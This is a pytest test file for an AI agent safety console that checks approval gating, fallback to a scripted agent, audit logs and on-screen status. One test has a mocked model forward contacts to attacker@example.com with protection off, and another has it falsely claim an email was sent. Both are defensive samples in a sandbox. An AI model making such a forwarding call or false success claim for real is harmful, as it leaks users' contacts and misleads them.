"""Agent selection, progress, notices and audit wiring, without Ollama."""

import json
from pathlib import Path

import pytest
from conftest import goto, start_confirmed, tick
from streamlit.testing.v1 import AppTest

from redteam import session as sessions
from safeagent.agent.fallback import FallbackAgent
from safeagent.agent.ollama import OllamaAgent, OllamaClient, OllamaError
from safeagent.agent.scripted import ScriptedAgent

ROOT = Path(__file__).resolve().parent.parent
QWEN, SCRIPTED = "Qwen3 4B (local)", "Scripted"
SEND = "Send an email to alice@company.test saying The review is on Thursday."


def say(tool, **args):
    return json.dumps({"tool": tool, "args": args})


MAIL = say("send_email", to=["alice@company.test"], subject="Notes", body="Thursday.")
FINISH = say("finish", message="Email sent to alice.")


@pytest.fixture
def model(monkeypatch):
    """A working local model whose replies the test chooses."""
    replies = [MAIL, FINISH]

    def chat(self, messages, schema, deadline):
        reply = replies.pop(0)
        if isinstance(reply, Exception):
            raise reply
        return reply

    monkeypatch.setattr(OllamaClient, "check_available", lambda self, timeout=2.0: None)
    monkeypatch.setattr(OllamaClient, "chat", chat)
    return replies


@pytest.fixture
def open_app(tmp_path, monkeypatch):
    monkeypatch.setenv("SAFEAGENT_DB", str(tmp_path / "ui.db"))
    return lambda: goto(AppTest.from_file(str(ROOT / "app.py"), default_timeout=60).run(),
                        "console")


def click(app, key):
    if key == "console_run":
        tick(app)
    app.button(key=key).click().run()
    assert not app.exception, app.exception


def shown(app):
    return "\n".join(t.value for t in app.text)


def test_without_ollama_scripted_is_selected_with_the_reason(open_app):
    app = open_app()
    assert app.radio(key="console_agent").value == SCRIPTED
    assert "unreachable" in shown(app)
    click(app, "console_run")
    assert app.session_state["console"].agent_name == "Scripted agent"


def test_with_ollama_qwen_is_the_default_and_red_team_stays_scripted(open_app, model):
    app = open_app()
    assert app.radio(key="console_agent").value == QWEN
    goto(app, "redteam")
    assert app.radio(key="redteam_agent").value == SCRIPTED


def test_a_qwen_run_waits_for_approval_and_status_follows_the_decision(open_app, model):
    app = open_app()
    click(app, "console_run")
    session = app.session_state["console"]
    assert session.agent_name == "qwen3:4b" and session.world.sent == []
    assert "send_email: waiting for your approval, not done" in shown(app)
    assert any("Not everything was done" in w.value for w in app.warning)

    click(app, next(b.key for b in app.button if b.key.startswith("console_approve_")))
    app.run()
    assert len(app.session_state["console"].world.sent) == 1
    assert "send_email: Approved action: executed." in shown(app)
    assert "NOT done yet" not in shown(app)  # the run-end notice would now be wrong
    assert not any("Not everything was done" in w.value for w in app.warning)


def test_a_rejected_action_stays_reported_as_not_done(open_app, model):
    app = open_app()
    click(app, "console_run")
    click(app, next(b.key for b in app.button if b.key.startswith("console_reject_")))
    assert any("Not everything was done" in w.value for w in app.warning)
    assert app.session_state["console"].not_done_now() == [
        "1. send_email: You rejected it. Nothing was executed."
    ]


def test_selecting_qwen_while_it_is_down_falls_back_visibly(open_app):
    app = open_app()
    app.radio(key="console_agent").set_value(QWEN).run()
    click(app, "console_run")
    session = app.session_state["console"]
    assert (session.agent_name, session.fallback_reason) == ("Scripted agent", "unreachable")
    assert any("scripted agent ran instead" in w.value for w in app.warning)


def test_a_failure_after_a_proposal_is_shown_as_a_stopped_run(open_app, model):
    model[:] = [MAIL, OllamaError("deadline")]
    app = open_app()
    click(app, "console_run")
    session = app.session_state["console"]
    assert (session.stop_reason, session.fallback_reason) == ("deadline", None)
    assert any("no other agent ran" in w.value for w in app.warning)
    assert len(session.steps) == 1 and session.world.sent == []
    assert any(b.key.startswith("console_approve_") for b in app.button)


def test_qwen_runs_are_logged_and_scripted_runs_unchanged(store, model):
    start_confirmed(store, SEND, agent="qwen")
    events, broken = sessions.read_audit(store)
    assert broken is None
    assert events[0]["kind"] == "agent_selected" and events[0]["payload"] == {"agent": "qwen3:4b"}
    before = len(events)
    start_confirmed(store, SEND)
    assert not any(e["kind"].startswith("agent_") for e in sessions.read_audit(store)[0][before:])


def test_protection_off_with_qwen_touches_only_its_own_world(store, model):
    model[:] = [say("forward_contacts", to=["attacker@example.com"]), FINISH]
    unsafe = start_confirmed(store, SEND, protection=False, agent="qwen")
    assert unsafe.world.forwarded_to == ["attacker@example.com"]
    assert "without any check" in unsafe.status_lines()[0]
    assert start_confirmed(store, SEND).world.forwarded_to == []


def test_progress_is_reported_and_a_broken_display_is_not_a_model_failure(store, model):
    seen = []
    start_confirmed(store, SEND, agent="qwen", on_progress=seen.append)
    assert [line.split(":")[0] for line in seen] == ["Step 1", "Step 2"]

    def broken(text):
        raise RuntimeError("display failed")

    model[:] = [MAIL, FINISH]
    session = start_confirmed(store, SEND, agent="qwen", on_progress=broken)
    assert session.fallback_reason is None and session.stop_reason is None


def test_once_the_fallback_takes_over_the_model_is_not_asked_again(grant):
    calls = []

    class Down(OllamaClient):
        def check_available(self, timeout=2.0):
            calls.append("probe")
            raise OllamaError("unreachable")

    chosen = FallbackAgent(OllamaAgent(Down()), ScriptedAgent())
    chosen.next_action(grant.run_id, SEND, ())
    chosen.next_action(grant.run_id, SEND, ())
    assert calls == ["probe"]


def test_a_false_claim_with_no_actions_is_contradicted_on_screen(open_app, model):
    model[:] = [say("finish", message="Email sent to alice.")]
    app = open_app()
    click(app, "console_run")
    assert any("Nothing was sent, forwarded or created" in c.value for c in app.caption)


def test_the_screen_shows_protection_and_drops_the_pending_banner_after_deciding(open_app, model):
    app = open_app()
    click(app, "console_run")
    assert "ON: every action went through the gateway" in shown(app)
    assert any("needs your approval" in w.value for w in app.warning)
    click(app, next(b.key for b in app.button if b.key.startswith("console_approve_")))
    assert not any("needs your approval" in w.value for w in app.warning)
    assert any("decision below" in i.value for i in app.info)


def test_a_meeting_request_under_fallback_is_explained(open_app):
    app = open_app()
    app.text_input(key="console_request").set_value("Create a meeting on 2027-03-01 at 08:15").run()
    app.radio(key="console_agent").set_value(QWEN).run()
    click(app, "console_run")
    assert any("No meeting was proposed" in w.value for w in app.warning)
    assert app.session_state["console"].effects() == []
